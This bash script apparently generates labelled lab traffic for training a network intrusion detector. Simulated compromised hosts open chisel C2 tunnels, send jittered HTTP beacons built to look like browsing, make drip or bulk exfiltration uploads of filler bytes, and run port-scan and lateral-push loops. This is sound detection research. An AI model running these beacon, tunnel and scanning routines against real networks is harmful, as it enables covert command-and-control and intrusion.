#!/usr/bin/env bash
# Runs INSIDE one host's network namespace (via `ip netns exec`), so every
# request it makes sources from that host's IP. Drives one simulated host for a
# whole episode:
#   - benign browsing to the c2 content server for the full capture (every host)
#   - if compromised: after the warmup, intermittent chisel C2 beacons for the
#     attack window (ATT&CK T1571/T1572/T1095), on top of the benign browsing
#
# A compromised host browsing normally too is the point: the model must separate
# the tunnel flows from the host's own benign flows, not just flag "talked to c2".
#
# Usage: host_agent.sh <role> <c2_ip> <benign_port> <tunnel_port> \
#                      <total_s> <warmup_s> <attack_s> <stop_file> <log_prefix>
# Env (per-host knobs, set by the launcher from the plan):
#   REQUESTS_PER_MIN JITTER_PCT                         (benign)
#   CHECK_IN_INTERVAL_S C2_JITTER_PCT PAYLOAD_BYTES REQUESTS_PER_CHECKIN  (tunnel)
#   ATTACK_CLASS                                        (protocol_tunneling|exfiltration)
#   CLOUD_UPLOAD_PORT UPLOAD_MODE UPLOAD_OBJECT_BYTES UPLOAD_INTERVAL_S UPLOAD_JITTER_PCT UPLOAD_BULK_BYTES UPLOAD_BULK_COUNT  (benign twin)
#   CLOUD_EXFIL_PORT  EXFIL_MODE  EXFIL_OBJECT_BYTES  EXFIL_INTERVAL_S  EXFIL_JITTER_PCT  EXFIL_BULK_BYTES  EXFIL_BULK_COUNT   (exfil)
#   PEER_TARGETS PEER_PORTS PEER_INTERVAL_MS PEER_PASSES   (benign health checks / recon fan-out)
#   PEER_PUSH_BYTES                                        (tool push: admin twin / lateral T1570)

set -uo pipefail

ROLE="${1:?role}"; C2_IP="${2:?c2_ip}"; BENIGN_PORT="${3:?benign_port}"
TUNNEL_PORT="${4:?tunnel_port}"; TOTAL_S="${5:?total_s}"; WARMUP_S="${6:?warmup_s}"
ATTACK_S="${7:?attack_s}"; STOP_FILE="${8:?stop_file}"; LOG_PREFIX="${9:?log_prefix}"

REQUESTS_PER_MIN="${REQUESTS_PER_MIN:-12}"
JITTER_PCT="${JITTER_PCT:-40}"
CHECK_IN_INTERVAL_S="${CHECK_IN_INTERVAL_S:-30}"
C2_JITTER_PCT="${C2_JITTER_PCT:-20}"
PAYLOAD_BYTES="${PAYLOAD_BYTES:-512}"
REQUESTS_PER_CHECKIN="${REQUESTS_PER_CHECKIN:-3}"
SERVICE_PORT_MATCH="${SERVICE_PORT_MATCH:-0}"
# Which attack a compromised host runs: protocol_tunneling (default) | exfiltration
ATTACK_CLASS="${ATTACK_CLASS:-protocol_tunneling}"
# Cloud-storage stand-in sinks (0/empty = scenario disabled). cloud_upload is the
# benign twin (every host); cloud_exfil is the labeled exfil channel.
CLOUD_UPLOAD_PORT="${CLOUD_UPLOAD_PORT:-0}"
CLOUD_EXFIL_PORT="${CLOUD_EXFIL_PORT:-0}"
UPLOAD_OBJECT_BYTES="${UPLOAD_OBJECT_BYTES:-500000}"
UPLOAD_INTERVAL_S="${UPLOAD_INTERVAL_S:-45}"
UPLOAD_JITTER_PCT="${UPLOAD_JITTER_PCT:-50}"
UPLOAD_MODE="${UPLOAD_MODE:-drip}"            # drip | bulk
UPLOAD_BULK_BYTES="${UPLOAD_BULK_BYTES:-50000000}"
UPLOAD_BULK_COUNT="${UPLOAD_BULK_COUNT:-2}"
EXFIL_OBJECT_BYTES="${EXFIL_OBJECT_BYTES:-500000}"
EXFIL_INTERVAL_S="${EXFIL_INTERVAL_S:-45}"
EXFIL_JITTER_PCT="${EXFIL_JITTER_PCT:-50}"
EXFIL_MODE="${EXFIL_MODE:-drip}"              # drip | bulk
EXFIL_BULK_BYTES="${EXFIL_BULK_BYTES:-50000000}"
EXFIL_BULK_COUNT="${EXFIL_BULK_COUNT:-2}"
# Peer probing to the far-segment target pool. Benign twin = monitoring/health
# checks (role benign, whole capture); attack = reconnaissance fan-out (role
# compromised, attack window). "-" / empty = disabled.
PEER_TARGETS="${PEER_TARGETS:--}"             # csv of target IPs, or "-"
PEER_PORTS="${PEER_PORTS:--}"                 # csv of ports, or "-"
PEER_INTERVAL_MS="${PEER_INTERVAL_MS:-6000}"  # gap between probes
PEER_PASSES="${PEER_PASSES:-0}"               # sweep repetitions, 0 = loop
# Tool push (lateral movement T1570 / admin file transfer). >0 enables an
# asymmetric upload to each peer alongside the connects. 0 = connect-only (recon).
PEER_PUSH_BYTES="${PEER_PUSH_BYTES:-0}"

# ── Benign browsing (background, runs for the whole capture) ─────────────────────
benign_browse() {
    C2_IP="$C2_IP" PORT="$BENIGN_PORT" RPM="$REQUESTS_PER_MIN" JIT="$JITTER_PCT" \
    STOP="$STOP_FILE" TOTAL="$TOTAL_S" python3 - <<'PY'
import os, time, json, random, urllib.request, urllib.error
host=os.environ["C2_IP"]; port=os.environ["PORT"]
rpm=float(os.environ["RPM"]); jit=float(os.environ["JIT"])/100.0
stop=os.environ["STOP"]; total=float(os.environ["TOTAL"])
base=f"http://{host}:{port}"
interval=60.0/rpm if rpm>0 else 5.0
# Varied paths -> varied response sizes (content_server is path-deterministic),
# so benign flows have a realistic spread instead of one uniform shape.
tmpl=["/", "/index.html", "/news/{n}", "/articles/{n}", "/search?q=item{n}",
      "/products/{n}", "/images/img{n}.png", "/profile/user{n}", "/docs/page{n}",
      "/api/v1/items/{n}", "/cart", "/login", "/about"]
end=time.time()+total; n=0
while time.time()<end and not os.path.exists(stop):
    p=random.choice(tmpl).format(n=random.randint(1,9999))
    method,data,hdr=("GET",None,{})
    if random.random()<0.2:
        method,data,hdr=("POST", json.dumps({"q":random.randint(1,999)}).encode(),
                         {"Content-Type":"application/json"})
    try:
        urllib.request.urlopen(urllib.request.Request(base+p,data=data,headers=hdr,method=method),timeout=10).read()
        n+=1
    except (urllib.error.URLError, OSError) as e:
        print(f"benign error: {e}", flush=True)
    time.sleep(max(0.2, interval*(1+random.uniform(-jit,jit))))
print(f"benign made {n} requests", flush=True)
PY
}

# ── Tunnel beacons (compromised only, during the attack window) ──────────────────
tunnel_beacons() {
    local local_port=19000 payload end up cpid
    payload="$(head -c "$PAYLOAD_BYTES" /dev/zero | tr '\0' 'x')"
    end=$(( $(date +%s) + ATTACK_S ))
    while [[ $(date +%s) -lt $end ]] && [[ ! -e "$STOP_FILE" ]]; do
        # bring the tunnel up: 127.0.0.1:local_port -> (via c2) -> c2:127.0.0.1:benign_port
        nohup chisel client "${C2_IP}:${TUNNEL_PORT}" \
            "${local_port}:127.0.0.1:${BENIGN_PORT}" >>"${LOG_PREFIX}.chisel.log" 2>&1 &
        cpid=$!
        up=false
        for _ in $(seq 1 10); do
            curl -s -o /dev/null "http://127.0.0.1:${local_port}/hello" && { up=true; break; }
            sleep 0.5
        done
        if $up; then
            for _ in $(seq 1 "$REQUESTS_PER_CHECKIN"); do
                curl -s -o /dev/null --data "$payload" \
                    -H "Content-Type: application/octet-stream" \
                    "http://127.0.0.1:${local_port}/submit" || true
            done
        fi
        kill "$cpid" 2>/dev/null || true; wait "$cpid" 2>/dev/null || true
        local remaining=$(( end - $(date +%s) ))
        [[ $remaining -le 0 ]] && break
        local secs
        secs="$(python3 -c "import random;i=float('${CHECK_IN_INTERVAL_S}');j=float('${C2_JITTER_PCT}')/100.0;r=float('${remaining}');print(max(0.0,min(i*(1+random.uniform(-j,j)),r)))")"
        sleep "$secs"
    done
    pkill -x chisel 2>/dev/null || true
}

# -- Quiet HTTP beacon (compromised + service_port_match; plain HTTP, no tunnel) --
# A realistic C2 check-in: plain HTTP to the c2 sink on TUNNEL_PORT, so the sensor
# records service=http exactly like benign browsing, with small/varied requests
# whose byte+packet counts overlap ordinary traffic. The remaining tell is the
# RHYTHM of the check-ins (a regular interval), which per-flow features do not
# expose -- that is deliberate (see docs/episodes.md: perceiving rhythm is phase 2).
http_beacon() {
    C2_IP="$C2_IP" PORT="$TUNNEL_PORT" CI="$CHECK_IN_INTERVAL_S" CJ="$C2_JITTER_PCT" \
    PB="$PAYLOAD_BYTES" RPC="$REQUESTS_PER_CHECKIN" ATTACK_S="$ATTACK_S" STOP="$STOP_FILE" \
    python3 - <<'PY'
import os, time, random, urllib.request, urllib.error
host=os.environ["C2_IP"]; port=os.environ["PORT"]
ci=float(os.environ["CI"]); cj=float(os.environ["CJ"])/100.0
pb=int(os.environ["PB"]); rpc=int(os.environ["RPC"])
attack=float(os.environ["ATTACK_S"]); stop=os.environ["STOP"]
base=f"http://{host}:{port}"
end=time.time()+attack; n=0
# One check-in = a short burst of small requests: poll for "tasks" and now and
# then post a small result. Varied paths -> varied response sizes, small payloads
# -> byte/packet shapes that overlap benign browsing. The regular INTERVAL between
# check-ins is the realistic signal, not any single flow's size.
while time.time()<end and not os.path.exists(stop):
    for _ in range(max(1, rpc)):
        poll=f"/task?id={random.randint(1,9999)}"
        try:
            urllib.request.urlopen(base+poll, timeout=10).read(); n+=1
        except (urllib.error.URLError, OSError) as e:
            print(f"beacon poll error: {e}", flush=True)
        if random.random()<0.5:
            data=b"x"*max(1, int(pb*random.uniform(0.5,1.0)))
            try:
                req=urllib.request.Request(base+"/submit", data=data,
                    headers={"Content-Type":"application/octet-stream"}, method="POST")
                urllib.request.urlopen(req, timeout=10).read(); n+=1
            except (urllib.error.URLError, OSError) as e:
                print(f"beacon post error: {e}", flush=True)
    remaining=end-time.time()
    if remaining<=0: break
    time.sleep(max(0.0, min(ci*(1+random.uniform(-cj,cj)), remaining)))
print(f"beacon made {n} requests", flush=True)
PY
}

# -- Cloud uploads (benign twin AND exfil share this loop) -----------------------
# POST objects to a cloud-storage stand-in sink over HTTPS (service=ssl). The
# sink acks small, so each flow is upload-asymmetric (orig_bytes >> resp_bytes)
# like a real PUT to object storage. Two shapes, chosen per host (seeded):
#   drip  — many mid-sized objects at a jittered interval for the whole DURATION
#           (low-and-slow exfil / incremental sync).
#   bulk  — a short burst of a few LARGE objects back-to-back, once, after a
#           random offset, then idle (an archive dump / scheduled backup).
# Benign and exfil draw from the SAME mode set and ranges (the hard reality-gap
# setting): no single flow — and no single burst shape — gives it away. The tell
# is per-host TOTAL volume + cadence, which per-flow features do not expose.
upload_loop() {
    local port="$1" mode="$2" center_bytes="$3" interval_s="$4" jitter_pct="$5" \
          bulk_bytes="$6" bulk_count="$7" duration_s="$8"
    C2_IP="$C2_IP" PORT="$port" MODE="$mode" CB="$center_bytes" IV="$interval_s" \
    JIT="$jitter_pct" BB="$bulk_bytes" BC="$bulk_count" DUR="$duration_s" \
    STOP="$STOP_FILE" python3 - <<'PY'
import os, ssl, time, random, urllib.request, urllib.error
host=os.environ["C2_IP"]; port=os.environ["PORT"]; mode=os.environ["MODE"]
cb=int(os.environ["CB"]); iv=float(os.environ["IV"]); jit=float(os.environ["JIT"])/100.0
bb=int(os.environ["BB"]); bc=int(os.environ["BC"])
dur=float(os.environ["DUR"]); stop=os.environ["STOP"]
base=f"https://{host}:{port}"
sslctx=ssl.create_default_context()           # self-signed sink -> don't verify
sslctx.check_hostname=False; sslctx.verify_mode=ssl.CERT_NONE

def put(size):
    data=b"x"*max(1024, size)
    req=urllib.request.Request(base+f"/upload/{random.randint(1,999999)}",
        data=data, headers={"Content-Type":"application/octet-stream"}, method="POST")
    urllib.request.urlopen(req, timeout=120, context=sslctx).read()

end=time.time()+dur; n=0
if mode=="bulk":
    # wait a random fraction of the window, then dump a few large archives
    time.sleep(random.uniform(0, max(0.0, dur*0.4)))
    for i in range(max(1, bc)):
        if time.time()>=end or os.path.exists(stop): break
        try:
            put(int(bb*random.uniform(0.7, 1.3))); n+=1
        except (urllib.error.URLError, OSError) as e:
            print(f"upload error: {e}", flush=True)
        time.sleep(random.uniform(0.5, 3.0))   # tight gap between archive parts
else:
    while time.time()<end and not os.path.exists(stop):
        try:
            put(int(cb*random.uniform(0.5, 1.5))); n+=1
        except (urllib.error.URLError, OSError) as e:
            print(f"upload error: {e}", flush=True)
        remaining=end-time.time()
        if remaining<=0: break
        time.sleep(max(0.5, min(iv*(1+random.uniform(-jit,jit)), remaining)))
print(f"upload loop ({port}, {mode}) sent {n} objects", flush=True)
PY
}

# -- Peer probing (benign health checks AND recon share this) --------------------
# Short TCP connect to each target:port (connect, read a little, close), with a
# gap between probes, repeated PASSES times (0 = loop until DURATION). Benign and
# recon call this identically; a single probe is the same flow either way. The
# difference the model must find is HOST-LEVEL: a monitor touches a few known
# hosts on a schedule; recon touches many (often new) hosts in a burst. Targets
# are on the far segment, so every probe crosses the sensor.
peer_probe() {
    local targets="$1" ports="$2" interval_ms="$3" passes="$4" duration_s="$5"
    [[ "$targets" == "-" || -z "$targets" || "$ports" == "-" ]] && return 0
    TGTS="$targets" PORTS="$ports" IVMS="$interval_ms" PASSES="$passes" \
    DUR="$duration_s" STOP="$STOP_FILE" python3 - <<'PY'
import os, time, socket, random
tgts=[t for t in os.environ["TGTS"].split(",") if t]
ports=[int(p) for p in os.environ["PORTS"].split(",") if p]
ivms=float(os.environ["IVMS"]); passes=int(os.environ["PASSES"])
dur=float(os.environ["DUR"]); stop=os.environ["STOP"]
end=time.time()+dur; n=0; p=0
def probe(ip, port):
    s=socket.socket(socket.AF_INET, socket.SOCK_STREAM); s.settimeout(3)
    try:
        s.connect((ip, port))              # closed port -> refused (REJ)
        try: s.recv(256)
        except OSError: pass
    except OSError:
        pass
    finally:
        s.close()
while time.time()<end and not os.path.exists(stop):
    order=tgts[:]; random.shuffle(order)
    for ip in order:
        for port in ports:
            if time.time()>=end or os.path.exists(stop): break
            probe(ip, port); n+=1
            time.sleep(max(0.0, min(ivms/1000.0, end-time.time())))
    p+=1
    if passes and p>=passes: break
print(f"peer probe made {n} connects over {p} pass(es)", flush=True)
PY
}

# -- Tool push to peers (lateral movement T1570 AND admin file transfer) ---------
# Upload a tool-sized payload to each peer (connect to the first reachable port,
# send bytes, close) -> an asymmetric peer flow (orig_bytes >> resp_bytes). The
# benign admin twin (patch/agent push) and lateral movement call this identically;
# the tell is host-level (which hosts, how many, new peers), not the push itself.
peer_push() {
    local targets="$1" ports="$2" push_bytes="$3" interval_ms="$4" passes="$5" duration_s="$6"
    [[ "$targets" == "-" || -z "$targets" || "$ports" == "-" || "$push_bytes" -le 0 ]] && return 0
    TGTS="$targets" PORTS="$ports" PB="$push_bytes" IVMS="$interval_ms" PASSES="$passes" \
    DUR="$duration_s" STOP="$STOP_FILE" python3 - <<'PY'
import os, time, socket, random
tgts=[t for t in os.environ["TGTS"].split(",") if t]
ports=[int(p) for p in os.environ["PORTS"].split(",") if p]
pb=int(os.environ["PB"]); ivms=float(os.environ["IVMS"]); passes=int(os.environ["PASSES"])
dur=float(os.environ["DUR"]); stop=os.environ["STOP"]
end=time.time()+dur; n=0; p=0
def push(ip):
    size=max(1024, int(pb*random.uniform(0.7, 1.3)))
    payload=b"x"*size
    for port in ports:                     # push to the first reachable port
        s=socket.socket(socket.AF_INET, socket.SOCK_STREAM); s.settimeout(10)
        try:
            s.connect((ip, port)); s.sendall(payload)
            try: s.recv(256)
            except OSError: pass
            s.close(); return True
        except OSError:
            s.close()
    return False
while time.time()<end and not os.path.exists(stop):
    order=tgts[:]; random.shuffle(order)
    for ip in order:
        if time.time()>=end or os.path.exists(stop): break
        if push(ip): n+=1
        time.sleep(max(0.0, min(ivms/1000.0, end-time.time())))
    p+=1
    if passes and p>=passes: break
print(f"peer push sent {n} tools over {p} pass(es)", flush=True)
PY
}

benign_browse >>"${LOG_PREFIX}.benign.log" 2>&1 &
bpid=$!

# Benign twin for recon/lateral: monitoring/health checks (and, for lateral, an
# admin host's file pushes) to a managed subset, whole capture, on benign hosts.
ppid=""; qpid=""
if [[ "$ROLE" == "benign" && "$PEER_TARGETS" != "-" ]]; then
    peer_probe "$PEER_TARGETS" "$PEER_PORTS" "$PEER_INTERVAL_MS" "$PEER_PASSES" "$TOTAL_S" \
        >>"${LOG_PREFIX}.peer.log" 2>&1 &
    ppid=$!
    if [[ "$PEER_PUSH_BYTES" -gt 0 ]]; then   # admin host (patch/agent pushes)
        peer_push "$PEER_TARGETS" "$PEER_PORTS" "$PEER_PUSH_BYTES" "$PEER_INTERVAL_MS" \
            "$PEER_PASSES" "$TOTAL_S" >>"${LOG_PREFIX}.push.log" 2>&1 &
        qpid=$!
    fi
fi

# Benign twin: legitimate cloud uploads for the WHOLE capture, on every host
# (incl. compromised). Only runs when the exfil scenario provides a sink.
upid=""
if [[ "$CLOUD_UPLOAD_PORT" != "0" ]]; then
    upload_loop "$CLOUD_UPLOAD_PORT" "$UPLOAD_MODE" "$UPLOAD_OBJECT_BYTES" \
        "$UPLOAD_INTERVAL_S" "$UPLOAD_JITTER_PCT" "$UPLOAD_BULK_BYTES" \
        "$UPLOAD_BULK_COUNT" "$TOTAL_S" >>"${LOG_PREFIX}.upload.log" 2>&1 &
    upid=$!
fi

if [[ "$ROLE" == "compromised" ]]; then
    sleep "$WARMUP_S"
    if [[ ! -e "$STOP_FILE" ]]; then
        case "$ATTACK_CLASS" in
            reconnaissance)
                # scan a broad subset of the far-segment pool, in a burst
                peer_probe "$PEER_TARGETS" "$PEER_PORTS" "$PEER_INTERVAL_MS" \
                    "$PEER_PASSES" "$ATTACK_S" >>"${LOG_PREFIX}.recon.log" 2>&1
                ;;
            lateral_movement)
                # move to a broad subset of peers: connect (T1021) + push a tool
                # (T1570), during the attack window
                peer_probe "$PEER_TARGETS" "$PEER_PORTS" "$PEER_INTERVAL_MS" \
                    "$PEER_PASSES" "$ATTACK_S" >>"${LOG_PREFIX}.lateral.log" 2>&1 &
                lpid=$!
                peer_push "$PEER_TARGETS" "$PEER_PORTS" "$PEER_PUSH_BYTES" \
                    "$PEER_INTERVAL_MS" "$PEER_PASSES" "$ATTACK_S" >>"${LOG_PREFIX}.lateral.log" 2>&1
                wait "$lpid" 2>/dev/null || true
                ;;
            exfiltration)
                # exfil to cloud during the attack window, on the labeled sink
                upload_loop "$CLOUD_EXFIL_PORT" "$EXFIL_MODE" "$EXFIL_OBJECT_BYTES" \
                    "$EXFIL_INTERVAL_S" "$EXFIL_JITTER_PCT" "$EXFIL_BULK_BYTES" \
                    "$EXFIL_BULK_COUNT" "$ATTACK_S" >>"${LOG_PREFIX}.exfil.log" 2>&1
                ;;
            *)
                if [[ "$SERVICE_PORT_MATCH" == "1" ]]; then
                    http_beacon >>"${LOG_PREFIX}.tunnel.log" 2>&1   # quiet plain-HTTP C2
                else
                    tunnel_beacons >>"${LOG_PREFIX}.tunnel.log" 2>&1  # loud chisel tunnel
                fi
                ;;
        esac
    fi
fi

wait "$bpid" 2>/dev/null || true
[[ -n "$upid" ]] && wait "$upid" 2>/dev/null || true
[[ -n "$ppid" ]] && wait "$ppid" 2>/dev/null || true
[[ -n "$qpid" ]] && wait "$qpid" 2>/dev/null || true
